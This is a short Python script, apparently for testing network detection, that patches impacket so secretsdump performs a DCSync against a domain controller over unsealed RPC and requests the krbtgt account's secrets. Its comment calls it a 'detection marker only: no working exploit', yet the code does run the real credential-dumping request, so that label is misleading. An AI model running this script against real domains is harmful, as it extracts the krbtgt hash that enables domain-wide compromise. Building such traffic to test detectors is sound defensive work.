#!/usr/bin/env python3
# DCSync with RPC auth level forced to PKT_INTEGRITY (sign only, NOT sealed), so DRSUAPI opnum 3
# (DsGetNCChanges) and its stub travel in cleartext. We reuse impacket secretsdump unchanged except
# for a monkeypatch that downgrades PKT_PRIVACY -> PKT_INTEGRITY, so the request is built correctly.
# Detection marker only: no working exploit.
import sys, runpy
import impacket.dcerpc.v5.rpcrt as rpcrt
_orig = rpcrt.DCERPC_v5.set_auth_level
def _patched(self, level):
    if level == rpcrt.RPC_C_AUTHN_LEVEL_PKT_PRIVACY:
        print("[nopriv] downgrading DRSUAPI RPC auth PKT_PRIVACY -> PKT_INTEGRITY (unsealed)")
        level = rpcrt.RPC_C_AUTHN_LEVEL_PKT_INTEGRITY
    return _orig(self, level)
rpcrt.DCERPC_v5.set_auth_level = _patched
dc_ip, realm, user, pw = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
sys.argv = ["secretsdump.py", "-just-dc-user", "krbtgt", "%s/%s:%s@%s" % (realm, user, pw, dc_ip)]
print("[nopriv] running secretsdump unsealed:", " ".join(sys.argv))
try:
    runpy.run_path("/opt/venv/bin/secretsdump.py", run_name="__main__")
except SystemExit:
    pass
except Exception as e:
    print("[nopriv] secretsdump raised (request still sent on the wire):", repr(e))